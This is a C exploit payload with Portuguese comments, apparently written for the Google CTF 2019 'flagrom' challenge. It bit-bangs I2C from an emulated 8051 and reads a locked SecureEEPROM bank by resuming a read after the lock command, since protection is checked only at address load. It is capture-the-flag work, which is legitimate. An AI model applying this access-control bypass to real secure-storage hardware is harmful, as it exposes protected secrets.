// Payload proprio do grupo para o desafio "flagrom" (Google CTF Quals 2019).
//
// Roda como "usercode" dentro do emulador 8051 do harness oficial, com acesso
// cru aos pinos SCL/SDA do barramento I2C que liga o 8051 a SecureEEPROM.
//
// Ideia da exploracao (ver write-up para a analise completa):
//   1. Comecar uma leitura sequencial a partir do endereco 0 (banco 0, ainda
//      sem protecao nesse momento).
//   2. SEM soltar o barramento (sem STOP), no meio da leitura, mandar o
//      comando que tranca TODOS os bancos da EEPROM.
//   3. Retomar a leitura mandando so o comando de "ler" de novo -- sem
//      recarregar o endereco. O hardware nao revalida a protecao nesse
//      caminho, entao a leitura continua direto pelo banco que acabou de
//      ser trancado.
//
// Em outras palavras: a trava de seguranca do seeprom.sv so e checada no
// passo de "carregar endereco" (quando se abre uma transacao de escrita).
// Retomar uma leitura sem passar por esse passo nao refaz a checagem.

__sfr __at(0xff) POWEROFF;
__sfr __at(0xfd) CHAROUT;
__sfr __at(0xfa) I2C_SCL;
__sfr __at(0xfb) I2C_SDA;

typedef unsigned char u8;
typedef unsigned char bool_t;
#define TRUE 1
#define FALSE 0

// Endereco de slave da SecureEEPROM nos dois modos de acesso expostos pelo
// dispositivo (ver seeprom.sv): acesso normal a memoria, e o comando de
// seguranca que tranca bancos.
#define SEEPROM_ADDR_MEM    0b10100000
#define SEEPROM_ADDR_SECURE 0b01010000
#define LOCK_ALL_BANKS      0b1111

static bool_t bus_open = FALSE;

static void put_char(u8 c) {
  CHAROUT = c;
}

static void print(const char *s) {
  while (*s) put_char(*s++);
}

// --- Primitivas de bit-banging do I2C -------------------------------------
// Protocolo padrao: dado muda com SCL em nivel baixo, e e lido/validado com
// SCL em nivel alto.

static void scl_set(bool_t v) { I2C_SCL = v; }
static void sda_set(bool_t v) { I2C_SDA = v; }
static bool_t sda_get(void)   { return I2C_SDA; }

static void i2c_open(void) {
  // START (ou repeated-START, se o barramento ja estiver aberto): SDA cai
  // enquanto SCL esta em nivel alto.
  if (bus_open) {
    sda_set(1);
    scl_set(1);
  }
  sda_set(0);
  scl_set(0);
  bus_open = TRUE;
}

static void i2c_close(void) {
  // STOP: SDA sobe enquanto SCL esta em nivel alto.
  sda_set(0);
  scl_set(1);
  sda_set(1);
  bus_open = FALSE;
}

static bool_t i2c_put_byte(u8 value) {
  u8 bit;
  bool_t nack;

  for (bit = 0; bit < 8; bit++) {
    sda_set((value & 0x80) != 0);
    scl_set(1);
    scl_set(0);
    value <<= 1;
  }

  // Bit de ACK/NACK devolvido pelo escravo.
  sda_set(1);
  scl_set(1);
  nack = sda_get();
  scl_set(0);

  return nack;  // 0 = confirmado (ACK), 1 = recusado (NACK)
}

static u8 i2c_get_byte(bool_t send_nack) {
  u8 bit, value = 0;

  for (bit = 0; bit < 8; bit++) {
    scl_set(1);
    value = (value << 1) | sda_get();
    scl_set(0);
  }

  // Confirma (ACK, pede mais um byte) ou recusa (NACK, encerra a leitura).
  sda_set(send_nack);
  scl_set(1);
  scl_set(0);

  return value;
}

static void emit_if_printable(u8 c) {
  if (c >= 0x20 && c < 0x7f) {
    put_char(c);
  }
}

// O banco protegido com a flag comeca no endereco 64 (ver firmware.c:
// "seeprom_write_byte(64 + i, FLAG[i])"). Ate chegar la, os bytes lidos sao
// so a mensagem de boas-vindas do banco 0 -- nao fazem parte da flag, entao
// o payload os descarta em silencio em vez de misturar tudo na saida.
#define FLAG_BANK_START 64
#define EEPROM_SIZE     128

void main(void) {
  u8 addr;

  // Passo 1: abre a transacao em modo escrita e carrega o endereco 0 (banco
  // 0, insecure neste momento) -- e aqui, e so aqui, que o endereco e
  // validado contra o estado atual de seguranca.
  i2c_open();
  i2c_put_byte(SEEPROM_ADDR_MEM);
  i2c_put_byte(0x00);

  // Troca para modo leitura SEM soltar o barramento (repeated-start).
  i2c_open();
  i2c_put_byte(SEEPROM_ADDR_MEM | 1);

  // Le o primeiro byte (endereco 0 -> 1) em silencio: so precisamos avancar
  // o endereco interno, o conteudo aqui nao interessa.
  i2c_get_byte(FALSE);

  // Passo 2: no meio da leitura, sem STOP, tranca TODOS os bancos. Isso so
  // altera a mascara de seguranca -- nao mexe na "autorizacao de leitura"
  // que ja foi concedida no passo 1.
  i2c_open();
  i2c_put_byte(SEEPROM_ADDR_SECURE | LOCK_ALL_BANKS);

  // Passo 3: retoma a leitura emitindo so o comando de "ler" de novo -- sem
  // recarregar o endereco. A autorizacao concedida no passo 1 continua
  // valendo, e o endereco segue de onde parou (agora dentro do banco que
  // acabamos de trancar).
  i2c_open();
  i2c_put_byte(SEEPROM_ADDR_MEM | 1);

  // Continua avancando em silencio pelo resto do banco 0 (enderecos 1..63);
  // so comeca a imprimir quando entrar de fato no banco travado (64+).
  // (o ponteiro de leitura do dispositivo ja esta em 1 neste ponto, pois a
  // leitura silenciosa acima consumiu o endereco 0.)
  print("[FLAG] ");
  for (addr = 1; addr < EEPROM_SIZE; addr++) {
    u8 is_last = (addr == EEPROM_SIZE - 1);
    u8 c = i2c_get_byte(is_last);

    if (addr >= FLAG_BANK_START) {
      if (c == '\0') break;  // fim da string da flag
      emit_if_printable(c);
    }
  }

  i2c_close();

  print("\n[payload] fim.\n");
  POWEROFF = 1;
}
